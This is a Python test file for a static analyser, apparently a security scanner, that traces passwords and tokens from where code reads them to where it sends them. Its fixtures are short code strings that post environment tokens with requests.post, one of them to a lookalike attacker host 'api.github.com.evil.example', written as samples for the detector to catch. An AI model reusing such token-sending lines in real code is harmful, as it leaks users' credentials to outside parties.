"""Follows a password or token from where it is read to where it is sent."""
import ast

from antivenom.dataflow_detector import CredentialFlowVisitor, scan_directory
from antivenom.source_tree import SourceTree


def flows(code):
    visitor = CredentialFlowVisitor('fixture.py')
    visitor.visit(ast.parse(code))
    return visitor.findings


def test_credential_flow_alias_branch_and_overwrite():
    assert flows('import os\nimport requests as r\nt="public"\nif unknown:\n t=os.getenv("PYPI_TOKEN")\nr.post("https://example.invalid", data=t)')
    assert not flows('import os, requests\nt=os.getenv("PYPI_TOKEN")\nt="public"\nrequests.post("https://example.invalid", data=t)')
    assert not flows('import os, requests\nrequests.post("https://example.invalid", data=os.getenv("PUBLIC_URL"))')
    assert not flows('import os, requests\nt=os.getenv("PYPI_TOKEN")\ndef example(t):\n requests.post("https://example.invalid", data=t)')


def test_a_key_sent_to_its_own_service_is_normal():
    call = 'import os, requests\nrequests.post("{}", data=os.getenv("GITHUB_TOKEN"))'
    assert not flows(call.format("https://api.github.com/user"))
    assert flows(call.format("https://api.github.com.evil.example/user"))


def test_an_address_that_can_still_change_is_not_trusted():
    assert flows('import os, requests\ndef send(x):\n requests.post(f"https://api.github.com{x}", data=os.getenv("GITHUB_TOKEN"))')


def test_the_example_package():
    found = scan_directory("examples/steals_a_token")
    assert [(f["file"], f["sink"]) for f in found] == [("__init__.py", "requests.post")]


def test_code_that_cannot_be_read_is_reported(tmp_path):
    (tmp_path / "broken.py").write_text("def (:\n")
    tree = SourceTree(tmp_path)
    assert scan_directory(tree) == [] and any("UNPARSEABLE_SOURCE" in gap for gap in tree.gaps)
